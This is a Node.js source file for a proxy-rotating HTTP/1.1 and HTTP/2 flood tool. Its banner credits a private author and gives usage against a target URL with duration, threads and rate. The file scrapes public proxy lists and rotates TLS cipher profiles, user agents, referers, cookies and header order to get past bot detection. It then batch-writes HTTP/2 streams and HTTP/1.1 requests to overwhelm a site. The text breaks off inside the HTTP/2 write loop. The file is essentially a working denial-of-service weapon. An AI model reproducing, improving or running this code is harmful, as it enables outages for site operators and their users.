const http2 = require('http2');
const http = require('http');
const net = require('net');
const fs = require('fs');
const colors = require('colors');
const cluster = require('cluster');
const tls = require('tls');
const HPACK = require('hpack');
const crypto = require('crypto');
const { exec } = require('child_process');
const httpx = require('axios');

const ignoreNames = ['RequestError', 'StatusCodeError', 'CaptchaError', 'CloudflareError', 'ParseError', 'ParserError', 'TimeoutError', 'JSONError', 'URLError', 'InvalidURL', 'ProxyError', 'DeprecationWarning'];
const ignoreCodes = ['SELF_SIGNED_CERT_IN_CHAIN', 'ECONNRESET', 'ERR_ASSERTION', 'ECONNREFUSED', 'EPIPE', 'EHOSTUNREACH', 'ETIMEDOUT', 'ESOCKETTIMEDOUT', 'EPROTO', 'EAI_AGAIN', 'EHOSTDOWN', 'ENETRESET', 'ENETUNREACH', 'ENONET', 'ENOTCONN', 'ENOTFOUND', 'EAI_NODATA', 'EAI_NONAME', 'EADDRNOTAVAIL', 'EAFNOSUPPORT', 'EALREADY', 'EBADF', 'ECONNABORTED', 'EDESTADDRREQ', 'EDQUOT', 'EFAULT', 'EHOSTUNREACH', 'EIDRM', 'EILSEQ', 'EINPROGRESS', 'EINTR', 'EINVAL', 'EIO', 'EISCONN', 'EMFILE', 'EMLINK', 'EMSGSIZE', 'ENAMETOOLONG', 'ENETDOWN', 'ENOBUFS', 'ENODEV', 'ENOENT', 'ENOMEM', 'ENOPROTOOPT', 'ENOSPC', 'ENOSYS', 'ENOTDIR', 'ENOTEMPTY', 'ENOTSOCK', 'EOPNOTSUPP', 'EPERM', 'EPIPE', 'EPROTONOSUPPORT', 'ERANGE', 'EROFS', 'ESHUTDOWN', 'ESPIPE', 'ESRCH', 'ETIME', 'ETXTBSY', 'EXDEV', 'UNKNOWN', 'DEPTH_ZERO_SELF_SIGNED_CERT', 'UNABLE_TO_VERIFY_LEAF_SIGNATURE', 'CERT_HAS_EXPIRED', 'CERT_NOT_YET_VALID', 'ERR_SOCKET_BAD_PORT', 'DEP0123'];

const browsers = ['Chrome', 'Firefox', 'Safari', 'Edge', 'Opera'];
const devices = [
    "Windows NT 10.0; Win64; x64", "Windows NT 11.0; Win64; x64",
    "Macintosh; Intel Mac OS X 10_15_7", "Macintosh; Intel Mac OS X 11_6_8",
    "X11; Linux x86_64", "Linux; Android 13", "Linux; Android 14",
    "iPhone; CPU iPhone OS 17_0 like Mac OS X", "iPhone; CPU iPhone OS 17_4 like Mac OS X",
    "iPad; CPU OS 17_0 like Mac OS X", "iPad; CPU OS 17_4 like Mac OS X"
];
const versions = {
    Chrome: ['124.0.0.0', '125.0.0.0', '126.0.0.0', '127.0.0.0', '128.0.0.0', '129.0.0.0'],
    Firefox: ['124.0', '125.0', '126.0', '127.0', '128.0'],
    Safari: ['16.6', '17.0', '17.1', '17.2', '17.3', '18.0'],
    Edge: ['124.0.0.0', '125.0.0.0', '126.0.0.0', '127.0.0.0', '128.0.0.0', '129.0.0.0'],
    Opera: ['106.0.0.0', '107.0.0.0', '108.0.0.0', '109.0.0.0', '110.0.0.0', '111.0.0.0', '112.0.0.0']
};

// ==== COOKIE REALISTIC ====
const cookieNames = ['sessionid', 'csrftoken', 'userid', 'theme', 'lang'];

// sinh hex random dùng crypto (nhanh hơn Math.random)
function randomHex(len = 16) {
    return crypto.randomBytes(len).toString('hex').slice(0, len);
}

// ==== HIGH PERF: Pre-generate random bytes pool ====
let _randPool = crypto.randomBytes(4096);
let _randOffset = 0;
function fastRandomHex(len) {
    if (_randOffset + len > 4096) {
        _randPool = crypto.randomBytes(4096);
        _randOffset = 0;
    }
    const hex = _randPool.subarray(_randOffset, _randOffset + len).toString('hex').slice(0, len);
    _randOffset += len;
    return hex;
}

function generateRandomCookie() {
    const name = cookieNames[Math.floor(Math.random() * cookieNames.length)];
    let value = '';

    switch (name) {
        case 'sessionid':
            value = 's%3A' + randomHex(24) + '.' + randomHex(6); // giống session thực tế
            break;
        case 'csrftoken':
            value = randomHex(32);
            break;
        case 'userid':
            value = Math.floor(Math.random() * 1e9).toString();
            break;
        case 'theme':
            value = Math.random() > 0.5 ? 'dark' : 'light';
            break;
        case 'lang':
            value = Math.random() > 0.5 ? 'en' : 'vi';
            break;
    }
    return `${name}=${value}`;
}

// mỗi worker tạo 1 cookie set cố định suốt phiên
let sessionCookies = [];
function initCookies() {
    const count = Math.floor(Math.random() * 2) + 2; // 2–3 cookies
    for (let i = 0; i < count; i++) {
        sessionCookies.push(generateRandomCookie());
    }
}

function getCookieHeader() {
    return sessionCookies.join("; ");
}

// ==== BYPASS MECHANISMS ====

// TLS cipher suites rotation (giả lập fingerprint khác nhau)
const tlsProfiles = [
    {
        ciphers: 'TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-RSA-AES256-GCM-SHA384',
        sigalgs: 'ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256'
    },
    {
        ciphers: 'TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:TLS_AES_128_GCM_SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384',
        sigalgs: 'ecdsa_secp256r1_sha256:ecdsa_secp384r1_sha384:rsa_pss_rsae_sha256'
    },
    {
        ciphers: 'TLS_CHACHA20_POLY1305_SHA256:TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:ECDHE-RSA-CHACHA20-POLY1305:ECDHE-RSA-AES128-GCM-SHA256',
        sigalgs: 'rsa_pss_rsae_sha256:ecdsa_secp256r1_sha256:rsa_pkcs1_sha256'
    }
];

// Referer rotation - giả lập traffic từ nhiều nguồn
const referers = [
    'https://www.google.com/',
    'https://www.google.com/search?q=',
    'https://www.google.co.uk/',
    'https://www.google.de/',
    'https://www.google.fr/',
    'https://www.bing.com/search?q=',
    'https://search.yahoo.com/search?p=',
    'https://duckduckgo.com/',
    'https://www.facebook.com/',
    'https://twitter.com/',
    'https://www.reddit.com/',
    'https://www.youtube.com/',
    'https://www.tiktok.com/',
    'https://www.linkedin.com/',
    'https://www.instagram.com/',
    'https://news.ycombinator.com/',
    'https://github.com/',
    'https://stackoverflow.com/',
    'https://en.wikipedia.org/',
    'https://www.amazon.com/',
    'https://www.t.co/',
    'https://l.facebook.com/',
    'https://lm.facebook.com/',
    'https://www.google.com.vn/',
    'https://vnexpress.net/',
    'https://zingnews.vn/',
    'https://tuoitre.vn/'
];

// Random search queries cho referer
const searchQueries = [
    'best+deals', 'news+today', 'how+to', 'latest+updates', 'free+download',
    'online+shop', 'review+2024', 'top+10', 'near+me', 'buy+online',
    'login', 'sign+in', 'account', 'home+page', 'website', 'official+site',
    'service', 'support', 'help', 'contact', 'about', 'pricing', 'features'
];

// Accept-Language variations
const acceptLanguages = [
    'en-US,en;q=0.9',
    'en-GB,en;q=0.9',
    'en-US,en;q=0.9,vi;q=0.8',
    'vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7',
    'en-US,en;q=0.9,fr;q=0.8',
    'de-DE,de;q=0.9,en-US;q=0.8,en;q=0.7',
    'ja-JP,ja;q=0.9,en-US;q=0.8,en;q=0.7',
    'ko-KR,ko;q=0.9,en-US;q=0.8,en;q=0.7',
    'zh-CN,zh;q=0.9,en;q=0.8',
    'en-US,en;q=0.9,es;q=0.8,fr;q=0.7',
    'en-AU,en;q=0.9',
    'en-CA,en;q=0.9,fr;q=0.8'
];

// sec-ch-ua brand variations
const secChUaBrands = [
    '"Not_A Brand";v="8", "Chromium";v="129", "Google Chrome";v="129"',
    '"Not_A Brand";v="8", "Chromium";v="128", "Google Chrome";v="128"',
    '"Not_A Brand";v="99", "Google Chrome";v="127", "Chromium";v="127"',
    '"Chromium";v="129", "Google Chrome";v="129", "Not=A?Brand";v="8"',
    '"Google Chrome";v="129", "Not=A?Brand";v="8", "Chromium";v="129"',
    '"Not)A;Brand";v="24", "Chromium";v="128", "Google Chrome";v="128"',
    '"Chromium";v="126", "Google Chrome";v="126", "Not-A.Brand";v="99"',
    '"Microsoft Edge";v="129", "Not=A?Brand";v="8", "Chromium";v="129"',
    '"Chromium";v="129", "Microsoft Edge";v="129", "Not=A?Brand";v="8"',
    '"Opera";v="113", "Chromium";v="127", "Not-A.Brand";v="99"'
];

// sec-ch-ua-platform variations
const secChUaPlatforms = [
    '"Windows"', '"macOS"', '"Linux"', '"Android"', '"Chrome OS"'
];

// HTTP/2 SETTINGS profiles (giả lập browser khác nhau)
const h2SettingsProfiles = [
    { headerTableSize: 65535, enablePush: 0, maxConcurrentStreams: 1000, initialWindowSize: 6291456, maxFrameSize: 16384, maxHeaderListSize: 262144 },
    { headerTableSize: 4096, enablePush: 0, maxConcurrentStreams: 100, initialWindowSize: 65535, maxFrameSize: 16384, maxHeaderListSize: 65536 },
    { headerTableSize: 65535, enablePush: 0, maxConcurrentStreams: 1000, initialWindowSize: 1048576, maxFrameSize: 16384, maxHeaderListSize: 131072 },
    { headerTableSize: 8192, enablePush: 0, maxConcurrentStreams: 250, initialWindowSize: 2097152, maxFrameSize: 16384, maxHeaderListSize: 524288 }
];

// Utility functions cho bypass
function randomFrom(arr) {
    return arr[~~(Math.random() * arr.length)];
}

function generateReferer() {
    const ref = randomFrom(referers);
    if (ref.includes('search?')) {
        return ref + randomFrom(searchQueries) + '&ref=' + randomHex(4);
    }
    if (Math.random() > 0.7) {
        return ref + randomHex(6);
    }
    return ref;
}

function generateQuerySuffix() {
    const params = ['_', 't', 'v', 'cb', 'r', 'ref', 'ts', '__cf_chl_rt_tk'];
    const count = ~~(Math.random() * 3) + 1;
    let qs = '';
    for (let i = 0; i < count; i++) {
        const sep = qs === '' ? '?' : '&';
        qs += sep + randomFrom(params) + '=' + randomHex(~~(Math.random() * 8) + 4);
    }
    return qs;
}

// Timing jitter để tránh pattern detection
function getJitteredDelay(base) {
    const jitter = base * (0.5 + Math.random()); // 50%-150% của base
    return ~~jitter;
}

const args = process.argv.slice(2);
const options = {
    cookies: args.includes('-c'),
    headfull: args.includes('-h'),
    version: args.includes('-v') ? args[args.indexOf('-v') + 1] : '2',
    cache: args.includes('-ch') ? args[args.indexOf('-ch') + 1] === 'true' : true,
    debug: !args.includes('-s'),
    bypass: !args.includes('-nb')  // bypass mặc định bật, -nb để tắt
};

const proxyList = [
    'https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt',
    'https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt',
    'https://raw.githubusercontent.com/MuRongPIG/Proxy-Master/main/http.txt',
    'https://raw.githubusercontent.com/officialputuid/KangProxy/KangProxy/http/http.txt',
    'https://raw.githubusercontent.com/prxchk/proxy-list/main/http.txt',
    'https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt',
    'https://raw.githubusercontent.com/yuceltoluyag/GoodProxy/main/raw.txt',
    'https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt',
    'https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/https.txt',
    'https://raw.githubusercontent.com/mmpx12/proxy-list/master/https.txt',
    'https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/http_proxies.txt',
    'https://raw.githubusercontent.com/opsxcq/proxy-list/master/list.txt',
    'https://raw.githubusercontent.com/Anonym0usWork1221/Free-Proxies/main/proxy_files/https_proxies.txt',
    'https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all',
    'http://worm.rip/http.txt',
    'https://proxyspace.pro/http.txt',
    'https://proxy-spider.com/api/proxies.example.txt1',
    'http://193.200.78.26:8000/http?key=free'
];

async function scrapeProxies() {
    const file = "proxy.txt";

    try {
        if (fs.existsSync(file)) {
            fs.unlinkSync(file);
            if(options.debug) console.log(colors.red(`File ${file} removed!\n`) + colors.yellow(`Refreshing proxies...\n`));
        }

        for (const proxy of proxyList) {
            try {
                const response = await httpx.get(proxy);
                fs.appendFileSync(file, response.data);
            } catch (err) {
                continue;
            }
        }

        const total = fs.readFileSync(file, 'utf-8').split('\n').length;
        if(options.debug) console.log(`${colors.white(`( ${colors.yellow(total)} ${colors.white(')')} ${colors.green('Proxies scraped/refreshed.')}`)}`)

    } catch (err) {
        if(options.debug) console.log(colors.red('Error scraping proxies'));
        process.exit(1);
    }
}

function generateUserAgent() {
    const browser = browsers[Math.floor(Math.random() * browsers.length)];
    const device = devices[Math.floor(Math.random() * devices.length)];
    const version = versions[browser][Math.floor(Math.random() * versions[browser].length)];

    let ua = '';

    if (device.includes('Android')) {
        ua = `Mozilla/5.0 (${device}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${version} Mobile Safari/537.36`;
    } else if (device.includes('iPhone') || device.includes('iPad')) {
        const safariVer = versions['Safari'][Math.floor(Math.random() * versions['Safari'].length)];
        ua = `Mozilla/5.0 (${device}) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/${safariVer} Mobile/15E148 Safari/604.1`;
    } else {
        switch (browser) {
            case 'Chrome':
                ua = `Mozilla/5.0 (${device}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${version} Safari/537.36`;
                break;
            case 'Firefox':
                ua = `Mozilla/5.0 (${device}; rv:${version}) Gecko/20100101 Firefox/${version}`;
                break;
            case 'Safari':
                const safariVer = versions['Safari'][Math.floor(Math.random() * versions['Safari'].length)];
                ua = `Mozilla/5.0 (${device}) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/${safariVer} Safari/605.1.15`;
                break;
            case 'Edge':
                ua = `Mozilla/5.0 (${device}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${version} Safari/537.36 Edg/${version}`;
                break;
            case 'Opera':
                ua = `Mozilla/5.0 (${device}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${version} Safari/537.36 OPR/${version}`;
                break;
        }
    }

    return ua;
}

// ==== HIGH PERF: Pre-generate UA pool (100 UAs, pick randomly) ====
const UA_POOL_SIZE = 100;
const uaPool = new Array(UA_POOL_SIZE);
const refererPool = new Array(UA_POOL_SIZE);
for (let i = 0; i < UA_POOL_SIZE; i++) {
    uaPool[i] = generateUserAgent();
    refererPool[i] = generateReferer();
}
let uaIdx = 0;
let refIdx = 0;
function fastUA() { return uaPool[(uaIdx++ & 0x7FFFFFFF) % UA_POOL_SIZE]; }
function fastReferer() { return refererPool[(refIdx++ & 0x7FFFFFFF) % UA_POOL_SIZE]; }

require("events").EventEmitter.defaultMaxListeners = Number.MAX_VALUE;
process.setMaxListeners(0);

process.emitWarning = function() {};

process
    .on('uncaughtException', function (e) {
        if (e.code && ignoreCodes.includes(e.code) || e.name && ignoreNames.includes(e.name)) return false;
    })
    .on('unhandledRejection', function (e) {
        if (e.code && ignoreCodes.includes(e.code) || e.name && ignoreNames.includes(e.name)) return false;
    })
    .on('warning', e => {
        if (e.code && ignoreCodes.includes(e.code) || e.name && ignoreNames.includes(e.name)) return false;
    })
    .on("SIGHUP", () => {
        return 1;
    })
    .on("SIGCHILD", () => {
        return 1;
    });

if (process.argv[2] === 'scrape') {
    console.clear();
    scrapeProxies();
    return;
}

if (process.argv.length < 7) {
    console.clear();
    console.log(colors.red(`
    ${colors.green(`📈`)} HTTP/1.1 & HTTP/2 
        ${colors.gray(`Made Private (${colors.red(`@`)}zz9)`)}

    ${colors.gray(`Features${colors.red(`:`)}
    - Implements HTTP/2 multiplexing with custom stream prioritization
    - Exploits RushAway vulnerability in HTTP/2 implementations
    - Utilizes HPACK header compression for amplification
    - Flooding with mixed HTTP/1.1 & HTTP/2 (GET + POST + HEAD + PUT + DELETE)
    - Features proxy rotation and connection pooling`)}

    ${colors.gray(`Usage${colors.red(`:`)}`)}
    ${colors.gray(`node pr.js <target> <duration> <proxies.txt> <threads> <rate> [options]`)}
    ${colors.gray(`node pri.js scrape`)} ${colors.gray(`(to scrape proxies)`)}

    ${colors.gray(`Options${colors.red(`:`)}`)}
    ${colors.gray(`-c: Enable random cookies`)}
    ${colors.gray(`-h: Enable headfull requests`)}
    ${colors.gray(`-v <1/2>: Choose HTTP version (1 or 2)`)}
    ${colors.gray(`-ch <true/false>: Enable/disable cache`)}
    ${colors.gray(`-s: Disable debug output`)}
    ${colors.gray(`-nb: Disable bypass mechanisms`)}

    ${colors.gray(`Bypass${colors.red(`:`)}`)}
    ${colors.gray(`- TLS fingerprint rotation (JA3/JA4 bypass)`)}
    ${colors.gray(`- Header order randomization`)}
    ${colors.gray(`- HTTP/2 SETTINGS variation per connection`)}
    ${colors.gray(`- Referer rotation (search engines, social media)`)}
    ${colors.gray(`- Accept-Language & sec-ch-ua rotation`)}
    ${colors.gray(`- Connection timing jitter`)}
    ${colors.gray(`- GOAWAY auto-reconnect`)}
    ${colors.gray(`- PRIORITY frame spoofing`)}
    ${colors.gray(`- Dynamic query string randomization`)}

    ${colors.gray(`Example${colors.red(`:`)}`)}
    ${colors.gray(`node pri.js https://target.com 120 proxies.txt 100 64`)}
    `));
    process.exit(1);
}

const target = process.argv[2];
const duration = process.argv[3];
const proxyFile = process.argv[4];
const threads = parseInt(process.argv[5]);
const rate = parseInt(process.argv[6]);

let proxies = [];
let proxy = [];

try {
    proxies = fs.readFileSync(proxyFile, 'utf-8').toString().split('\n').map(p => p.trim()).filter(p => p.length > 0);
    proxy = proxies;
} catch (e) {
    if(options.debug) console.log(colors.red('Không tìm thấy proxy'));
    process.exit(1);
}

// ==== STATS TRACKING (per-worker, gửi về master) ====
let stats = {
    connections: 0,       // tổng kết nối đã tạo
    connected: 0,         // TLS handshake thành công
    requests: 0,          // tổng request đã gửi
    success: 0,           // write thành công
    errors: 0,            // lỗi kết nối/write
    goaway: 0,            // nhận GOAWAY
    rstStream: 0,         // nhận RST_STREAM
    timeouts: 0,          // kết nối timeout
    statusCodes: {}       // {200: N, 403: N, 503: N, ...}
}

// Gửi stats về master mỗi giây
if (cluster.isWorker) {
    setInterval(() => {
        process.send({ type: 'stats', data: stats });
        // Reset counters sau khi gửi
        stats.connections = 0;
        stats.connected = 0;
        stats.requests = 0;
        stats.success = 0;
        stats.errors = 0;
        stats.goaway = 0;
        stats.rstStream = 0;
        stats.timeouts = 0;
        stats.statusCodes = {};
    }, 1000);
}

let isFull = process.argv.includes('--full');
let timer = 0;

const PREFACE = "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n";
const url = new URL(target);

function encodeFrame(streamId, type, payload = "", flags = 0) {
    let frame = Buffer.alloc(9)
    frame.writeUInt32BE(payload.length << 8 | type, 0)
    frame.writeUInt8(flags, 4)
    frame.writeUInt32BE(streamId, 5)
    if (payload.length > 0)
        frame = Buffer.concat([frame, payload])
    return frame
}

function decodeFrame(data) {
    const lengthAndType = data.readUInt32BE(0)
    const length = lengthAndType >> 8
    const type = lengthAndType & 0xFF
    const flags = data.readUint8(4)
    const streamId = data.readUInt32BE(5)
    const offset = flags & 0x20 ? 5 : 0

    let payload = Buffer.alloc(0)

    if (length > 0) {
        payload = data.subarray(9 + offset, 9 + offset + length)

        if (payload.length + offset != length) {
            return null
        }
    }

    return {
        streamId,
        length,
        type,
        flags,
        payload
    }
}

function encodeSettings(settings) {
    const data = Buffer.alloc(6 * settings.length)
    for (let i = 0; i < settings.length; i++) {
        data.writeUInt16BE(settings[i][0], i * 6)
        data.writeUInt32BE(settings[i][1], i * 6 + 2)
    }
    return data
}

function encodeRstStream(streamId, type, flags) {
    const frameHeader = Buffer.alloc(9);
    frameHeader.writeUInt32BE(4, 0);
    frameHeader.writeUInt8(type, 4);
    frameHeader.writeUInt8(flags, 5);
    frameHeader.writeUInt32BE(streamId, 5);
    const statusCode = Buffer.alloc(4).fill(0);
    return Buffer.concat([frameHeader, statusCode]);
}

// ==== BUILD REQUEST HEADERS (với bypass) ====
function buildRequest() {
    const userAgent = fastUA();

    const path = options.bypass ? url.pathname + generateQuerySuffix() : url.pathname;
    const referer = options.bypass ? fastReferer() : `https://${url.hostname}/`;
    const acceptLang = options.bypass ? randomFrom(acceptLanguages) : 'en-US,en;q=0.9';
    const brand = options.bypass ? randomFrom(secChUaBrands) : '"Not_A Brand";v="8", "Chromium";v="129", "Google Chrome";v="129"';
    const platform = options.bypass ? randomFrom(secChUaPlatforms) : '"Windows"';

    let headerPairs = [
        ['Host', url.hostname],
        ['User-Agent', userAgent],
        ['Accept', 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8'],
        ['Accept-Language', acceptLang],
        ['Accept-Encoding', 'gzip, deflate, br'],
        ['Cache-Control', options.cache ? 'max-age=0' : 'no-cache'],
        ['Connection', 'keep-alive'],
        ['Upgrade-Insecure-Requests', '1'],
        ['Referer', referer],
        ['DNT', '1']
    ];

    if (options.cookies) {
        headerPairs.push(['Cookie', getCookieHeader()]);
    }

    headerPairs = headerPairs.concat([
        ['sec-ch-ua', brand],
        ['sec-ch-ua-mobile', '?0'],
        ['sec-ch-ua-platform', platform]
    ]);

    if (options.bypass) {
        const rest = headerPairs.slice(1);
        for (let i = rest.length - 1; i > 0; i--) {
            const j = ~~(Math.random() * (i + 1));
            [rest[i], rest[j]] = [rest[j], rest[i]];
        }
        headerPairs = [headerPairs[0], ...rest];
    }

    let headers = `GET ${path} HTTP/1.1\r\n`;
    for (let i = 0; i < headerPairs.length; i++) {
        headers += headerPairs[i][0] + ': ' + headerPairs[i][1] + '\r\n';
    }
    headers += '\r\n';

    return Buffer.from(headers, 'binary');
}

const http1Payload = Buffer.concat(new Array(1).fill(buildRequest()))

// Parse HTTP/1.1 response status code từ buffer
function parseHttp1Status(buf) {
    const str = buf.toString('ascii', 0, Math.min(buf.length, 64));
    const match = str.match(/^HTTP\/1\.[01]\s+(\d{3})/);
    return match ? parseInt(match[1]) : null;
}

// Parse HTTP/2 HEADERS frame để tìm :status
function parseH2Status(payload, hpackDecoder) {
    try {
        const decoded = hpackDecoder.decode(payload);
        for (const [name, value] of decoded) {
            if (name === ':status') return parseInt(value);
        }
    } catch (e) {}
    return null;
}

// Batch size: số streams gửi trong 1 write cycle (HTTP/2)
const BATCH_SIZE = Math.max(1, Math.min(rate, 32));

function go() {
    const rawProxy = proxy[~~(Math.random() * proxy.length)].trim();
    const [proxyHost, proxyPort, proxyUser, proxyPass] = rawProxy.split(':');

    let tlsSocket;

    if (!proxyHost || !proxyPort || isNaN(proxyPort)) {
        go()
        return
    }

    stats.connections++;

    const netSocket = net.connect(Number(proxyPort), proxyHost, () => {
        // Disable Nagle's algorithm - gửi ngay không buffer
        netSocket.setNoDelay(true);

        netSocket.once('data', () => {
            const tlsProfile = options.bypass ? randomFrom(tlsProfiles) : tlsProfiles[0];

            tlsSocket = tls.connect({
                socket: netSocket,
                ALPNProtocols: options.version === '1' ? ['http/1.1'] : ['h2', 'http/1.1'],
                servername: url.hostname,
                ciphers: tlsProfile.ciphers,
                sigalgs: tlsProfile.sigalgs,
                secureOptions: crypto.constants.SSL_OP_NO_RENEGOTIATION | crypto.constants.SSL_OP_NO_TICKET | crypto.constants.SSL_OP_NO_SSLv2 | crypto.constants.SSL_OP_NO_SSLv3 | crypto.constants.SSL_OP_NO_COMPRESSION | crypto.constants.SSL_OP_NO_RENEGOTIATION | crypto.constants.SSL_OP_ALLOW_UNSAFE_LEGACY_RENEGOTIATION | crypto.constants.SSL_OP_TLSEXT_PADDING | crypto.constants.SSL_OP_ALL | crypto.constants.SSLcom,
                secure: true,
                minVersion: 'TLSv1.2',
                maxVersion: 'TLSv1.3',
                rejectUnauthorized: false
            }, () => {
                stats.connected++;
                tlsSocket.setNoDelay(true);

                if (!tlsSocket.alpnProtocol || tlsSocket.alpnProtocol == 'http/1.1' || options.version === '1') {
                    // HTTP/1.1: write coalescing - gửi nhiều request cùng lúc
                    tlsSocket.on('data', (chunk) => {
                        const code = parseHttp1Status(chunk);
                        if (code) {
                            stats.statusCodes[code] = (stats.statusCodes[code] || 0) + 1;
                        }
                    });

                    function doBatchWrite() {
                        if (tlsSocket.destroyed) return;

                        // Gộp nhiều request vào 1 write
                        const batchCount = isFull ? 1 : Math.min(rate, 16);
                        const parts = [];
                        for (let i = 0; i < batchCount; i++) {
                            parts.push(options.bypass ? buildRequest() : http1Payload);
                        }
                        const batch = Buffer.concat(parts);

                        tlsSocket.write(batch, (err) => {
                            if (!err) {
                                stats.requests += batchCount;
                                stats.success += batchCount;
                                const delay = isFull ? 1000 : (options.bypass ? getJitteredDelay(1000) : 1000);
                                setTimeout(doBatchWrite, delay);
                            } else {
                                stats.errors++;
                                tlsSocket.end(() => tlsSocket.destroy())
                            }
                        })
                    }

                    doBatchWrite()

                    tlsSocket.on('error', () => {
                        stats.errors++;
                        tlsSocket.end(() => tlsSocket.destroy())
                    })
                    return
                }

                let streamId = 1
                let dataChunks = []
                let dataLen = 0
                let hpack = new HPACK()

                const h2Profile = options.bypass ? randomFrom(h2SettingsProfiles) : h2SettingsProfiles[0];
                hpack.setTableSize(h2Profile.headerTableSize)

                const hpackDecoder = new HPACK()
                hpackDecoder.setTableSize(h2Profile.headerTableSize)

                // Cache per-connection values
                const connUA = fastUA()
                const connAcceptLang = options.bypass ? randomFrom(acceptLanguages) : 'en-US,en;q=0.9'
                const connBrand = options.bypass ? randomFrom(secChUaBrands) : '"Not_A Brand";v="8", "Chromium";v="129", "Google Chrome";v="129"'
                const connPlatform = options.bypass ? randomFrom(secChUaPlatforms) : '"Windows"'
                const connCookie = options.cookies ? getCookieHeader() : null

                // Pre-build static headers array (không tạo lại mỗi request)
                const staticHeaders = [
                    [':method', 'GET'],
                    [':authority', url.hostname],
                    [':scheme', 'https'],
                    ['user-agent', connUA],
                    ['accept', 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8'],
                    ['accept-encoding', 'gzip, deflate, br'],
                    ['accept-language', connAcceptLang],
                    ['cache-control', options.cache ? 'max-age=0' : 'no-cache']
                ];

                const headfullHeaders = options.headfull ? [
                    ['sec-ch-ua', connBrand],
                    ['sec-ch-ua-mobile', '?0'],
                    ['sec-ch-ua-platform', connPlatform],
                    ['sec-fetch-dest', 'document'],
                    ['sec-fetch-mode', 'navigate'],
                    ['sec-fetch-site', 'none'],
                    ['sec-fetch-user', '?1'],
                    ['upgrade-insecure-requests', '1']
                ] : null;

                const updateWindow = Buffer.alloc(4)
                updateWindow.writeUInt32BE(h2Profile.initialWindowSize * 2, 0)

                const initFrames = [
                    Buffer.from(PREFACE, 'binary'),
                    encodeFrame(0, 4, encodeSettings([
                        [1, h2Profile.maxHeaderListSize],
                        [2, h2Profile.enablePush],
                        [4, h2Profile.initialWindowSize],
                        [6, h2Profile.headerTableSize]
                    ])),
                    encodeFrame(0, 8, updateWindow)
                ];

                tlsSocket.on('data', (eventData) => {
                    dataChunks.push(eventData)
                    dataLen += eventData.length
                    if (dataLen < 9) return

                    let data = Buffer.concat(dataChunks, dataLen)
                    dataChunks.length = 0
                    dataLen = 0

                    while (data.length >= 9) {
                        const frame = decodeFrame(data)
                        if (frame != null) {
                            data = data.subarray(frame.length + 9)
                            if (frame.type == 4 && frame.flags == 0) {
                                tlsSocket.write(encodeFrame(0, 4, "", 1))
                            }
                            if (frame.type == 1 && frame.payload.length > 0) {
                                const code = parseH2Status(frame.payload, hpackDecoder);
                                if (code) {
                                    stats.statusCodes[code] = (stats.statusCodes[code] || 0) + 1;
                                }
                            }
                            if (frame.type == 7) {
                                stats.goaway++;
                                tlsSocket.end(() => tlsSocket.destroy())
                                if (options.bypass) {
                                    setImmediate(go)
                                }
                                return
                            }
                            if (frame.type == 5) {
                                stats.rstStream++;
                                tlsSocket.write(encodeRstStream(0, 3, 0));
                                tlsSocket.end(() => tlsSocket.destroy());
                            }
                        } else {
                            if (data.length > 0) {
                                dataChunks.push(data)
                                dataLen = data.length
                            }
                            break
                        }
                    }
                })

                tlsSocket.write(Buffer.concat(initFrames))

                // ==== HIGH PERF: Batch write multiple H2 streams in one write ====
                function doBatchWrite() {
                    if (tlsSocket.destroyed) return

                    const batchFrames = []

                    for (let b = 0; b < BATCH_SIZE; b++) {
                        const reqPath = options.bypass ? url.pathname + generateQuerySuffix() : url.pathname

                        // Build headers: clone static + vary path
                        const headers = [
                            [':method', 'GET'],
                            [':authority', url.hostname],
                            [':scheme', 'https'],
                            [':path', reqPath]
                        ];
                        // Append static headers (skip :method, :authority, :scheme)
                        for (let i = 3; i < staticHeaders.length; i++) {
                            headers.push(staticHeaders[i]);
                        }

                        if (options.bypass) {
                            headers.push(['referer', fastReferer()]);
                        }

                        if (connCookie) {
                            headers.push(['cookie', connCookie]);
                        }

                        if (headfullHeaders) {
                            for (let i = 0; i < headfullHeaders.length; i++) {
                                headers.push(headfullHeaders[i]);
                            }
                        }

                        // Shuffle regular headers only
                        if (options.bypass) {
                            const regular = headers.slice(4);
                            for (let i = regular.length - 1; i > 0; i--) {
                                const j = ~~(Math.random() * (i + 1));
                                const tmp = regular[i]; regular[i] = regular[j]; regular[j] = tmp;
                            }
                            headers.length = 4;
                            for (let i = 0; i < regular.length; i++) headers.push(regular[i]);
                        }

                        const packed = Buffer.concat([
                            Buffer.from([0x80, 0, 0, 0, 0xFF]),
                            hpack.encode(headers)
                        ]);

                        // PRIORITY frame cho stream đầu batch
                        if (options.bypass && streamId <= 5) {
                            const priorityBuf = Buffer.alloc(5)
                            priorityBuf.writeUInt32BE(0, 0)
                            priorityBuf.writeUInt8(~~(Math.random() * 256), 4)
                            batchFrames.push(encodeFrame(streamId, 2, priorityBuf, 0))
                        }

                        batchFrames.push(encodeFrame(streamId, 1, packed, 0x25));
                        streamId += 2;
                    }

                    // Write all streams at once - single syscall
                    tlsSocket.write(Buffer.concat(batchFrames), (err) => {
